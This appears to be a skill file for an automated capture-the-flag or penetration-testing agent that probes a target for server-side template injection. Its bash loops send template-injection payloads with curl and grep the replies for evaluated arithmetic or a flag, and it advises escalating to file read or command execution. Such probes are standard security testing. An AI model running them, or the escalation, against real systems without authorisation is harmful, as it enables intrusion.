---
id: gap-web-ssti-probe
name: SSTI template injection probe
description: Send common template-injection payloads and detect evaluated arithmetic or the flag.
category: web
triggers: [ssti, template injection, jinja, twig, freemarker, velocity]
tools: [curl, grep]
artifacts: []
requires: [target]
auto: true
trusted: true
priority: 84
network: true
validation: authored
version: 1.0.0
level: advanced
depends_on: [web-category-overview, challenge-client-side-template-injection-csti-a2a59b]
references: [skill:web-category-overview, skill:challenge-client-side-template-injection-csti-a2a59b]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: authored
---
# SSTI probe

## Steps

### 1. Send engine-specific arithmetic payloads

```bash
for p in '{{7*7}}' '${7*7}' '<%= 7*7 %>' '#{7*7}' '{{7*"7"}}'; do
  echo "== $p"
  curl -sS --max-time 10 -G --data-urlencode "q=$p" "{target}" 2>/dev/null | head -c 2000
  echo
done
```

### 2. Detect evaluation

```bash
for p in '{{7*7}}' '${7*7}' '<%= 7*7 %>'; do
  curl -sS --max-time 10 -G --data-urlencode "q=$p" "{target}" 2>/dev/null \
    | grep -aE '49|flag\{' | head -5
done
```

## Expected

A `49` response or reflected payload indicates SSTI; escalate to engine-specific
file read or command execution.
